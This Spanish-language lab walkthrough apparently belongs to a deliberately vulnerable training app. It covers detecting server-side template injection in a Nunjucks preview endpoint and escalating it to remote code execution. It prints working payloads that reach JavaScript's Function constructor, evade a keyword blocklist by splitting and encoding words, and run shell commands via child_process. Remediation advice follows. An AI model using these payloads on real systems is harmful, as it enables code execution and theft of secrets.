# 🧪 Server-Side Template Injection (SSTI)

**Dónde:** **Mi perfil → Alertas → Mensaje de tu alerta de saldo** (botón *Ver cómo se verá*) → `POST /api/v1/notifications/template {"template":"..."}`.
El servidor renderiza tu plantilla con **Nunjucks** (`env.renderString(template, ctx)`). Hay un "WAF" que bloquea las palabras literales `process`, `require`, `child_process`, `mainModule`, `execSync`.

### <a id="ssti-detect"></a>Detección ★
<details><summary>🧭 Ruta de explotación</summary>

1. Polyglot de detección: `${{<%[%'"}}%\.` → error de plantilla = motor sensible.
2. Árbol de decisión (PortSwigger):
   - `{{7*7}}` → `49` ✅ (Jinja2/Twig/Nunjucks)
   - `{{7*'7'}}` → Jinja2 = `7777777`, Twig = `49`, Nunjucks = `49`
   - `{{ range }}` / `{{ cycler }}`: existen solo en Nunjucks → **motor identificado**
3. Envía `Hola {{7*7}}` → la vista previa muestra `Hola 49` → flag.

</details>

**Remediación y buenas prácticas:** No devuelvas los errores del motor de plantillas al cliente: revelan el motor y su versión. No renderices plantillas escritas por el usuario. Si la funcionalidad lo exige, ofrece variables predefinidas que se reemplazan con un formateador simple, o un motor *logic-less* (Mustache) con sandbox.

### <a id="ssti-rce"></a>SSTI → RCE evadiendo la lista negra ★★★★
**Objetivo:** leer la variable de entorno `CANDELA_SSTI_FLAG`.

<details><summary>🧭 Ruta de explotación</summary>

1. En Nunjucks, `range` es una función global; `range.constructor` es `Function`, así que `range.constructor("código")()` ejecuta JavaScript arbitrario.
2. Payload clásico (bloqueado por el WAF):
   ```
   {{ range.constructor("return process.env")() }}
   ```
3. El WAF busca el texto literal. Construye la palabra en tiempo de ejecución:
   ```
   {{ range.constructor("return global['pro'+'cess'].env.CANDELA_SSTI_FLAG")() }}
   ```
   Otras evasiones válidas:
   ```
   {{ range.constructor("return global[String.fromCharCode(112,114,111,99,101,115,115)].env")() }}
   {{ range.constructor("return eval(atob('cHJvY2Vzcy5lbnYuQ0FOREVMQV9TU1RJX0ZMQUc='))")() }}
   ```
4. RCE completo (solo en tu laboratorio):
   ```
   {{ range.constructor("const p=global['pro'+'cess'];return p['main'+'Module']['req'+'uire']('child_pro'+'cess')['exec'+'Sync']('id').toString()")() }}
   {{ range.constructor("return global['pro'+'cess'].getBuiltinModule('child_pro'+'cess')['exec'+'Sync']('id').toString()")() }}
   ```
   Ojo: `'child'+'_process'` **no** sirve. El texto `_process` contiene la palabra prohibida `process`. Hay que partir la palabra misma: `'child_pro'+'cess'`.
   ```
   ```

</details>

**Payloads de referencia por motor:** ver `/docs.html?d=checklist` (Jinja2, Twig, Freemarker, Velocity, Thymeleaf, ERB, Handlebars, Nunjucks, Pug).

**Remediación:** no renderizar plantillas controladas por el usuario; si es necesario, usar motores *logic-less* (Mustache) o sandbox real, y pasar los datos solo como variables. Las listas negras de palabras no funcionan.
